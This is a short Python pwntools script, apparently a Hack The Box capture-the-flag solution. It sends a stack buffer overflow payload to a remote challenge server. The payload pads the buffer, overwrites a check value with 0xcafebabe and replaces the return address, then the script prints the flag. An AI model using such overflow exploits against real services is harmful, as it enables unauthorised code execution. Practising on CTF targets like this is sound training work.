from pwn import *
import struct

# Open connection
IP   = '83.136.255.106' 
PORT = 47215      


#explo procces
context.log_level = 'info'
r    = remote(IP, PORT)

ret_addr = 0x40123f
payload  = b'A'*32             
payload += b'B'*8              
payload += struct.pack('<I', 0xcafebabe)  
payload += b'C'*(56-44)        
payload += b'D'*8              
payload += struct.pack('<Q', ret_addr)  

r.sendline(payload)

data = r.recvall(timeout=3) or b''
if b'HTB' in data:
    success(f"Flag --> {data[data.find(b'HTB'):].decode(errors='ignore').strip()}")
else:
    print(data.decode(errors='ignore'))
    warn("String 'HTB' tidak ditemukan di output.")

r.close()